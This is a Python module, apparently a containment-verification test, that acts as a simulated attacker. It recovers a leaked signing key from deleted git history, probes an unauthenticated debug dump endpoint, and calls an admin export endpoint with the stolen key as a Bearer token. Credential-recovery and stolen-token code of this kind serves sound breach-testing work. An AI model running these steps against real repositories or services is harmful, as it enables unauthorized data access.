"""Independent CAIRN-style rogue attacker probe for live breach & containment proof.

1. Mines deleted git history (``git log -p``) to recover the leaked ``v1`` key.
2. Probes ``GET /debug/dump`` (unauthenticated data leak).
3. Probes ``GET /v1/admin/export`` with ``Authorization: Bearer <leaked_key>``.

Before containment: both endpoints return ``200 OK`` (``COMPROMISED``).
After containment: ``/debug/dump`` returns ``403`` and ``/v1/admin/export``
returns ``401`` (``BLOCKED``).
"""

from __future__ import annotations

import re
import subprocess
import urllib.error
import urllib.request
from dataclasses import dataclass
from pathlib import Path

KEY_PATTERN = re.compile(r"SIGNING_KEY=([A-Za-z0-9_-]+)")


@dataclass(frozen=True)
class ProbeReport:
    recovered_key_prefix: str
    debug_dump_status: int
    admin_export_status: int
    compromised: bool


def _recover_key_from_git_history(repo_dir: Path) -> str:
    proc = subprocess.run(
        ["git", "-C", str(repo_dir), "log", "-p", "--", "dev_bootstrap.env"],
        check=True,
        capture_output=True,
        text=True,
    )
    match = KEY_PATTERN.search(proc.stdout)
    if not match:
        raise RuntimeError("Attacker failed to recover leaked signing key from git history.")
    return match.group(1)


def _http_get(url: str, headers: dict[str, str] | None = None) -> int:
    req = urllib.request.Request(url, headers=headers or {}, method="GET")
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return int(resp.status)
    except urllib.error.HTTPError as err:
        return int(err.code)


def run_exploit_probe(base_url: str, repo_dir: Path) -> ProbeReport:
    """Execute the live exploit probe against ``base_url``."""
    stolen_key = _recover_key_from_git_history(repo_dir)
    debug_status = _http_get(f"{base_url}/debug/dump")
    admin_status = _http_get(
        f"{base_url}/v1/admin/export",
        headers={"Authorization": f"Bearer {stolen_key}"},
    )
    compromised = (debug_status == 200) or (admin_status == 200)
    return ProbeReport(
        recovered_key_prefix=stolen_key[:14] + "...",
        debug_dump_status=debug_status,
        admin_export_status=admin_status,
        compromised=compromised,
    )
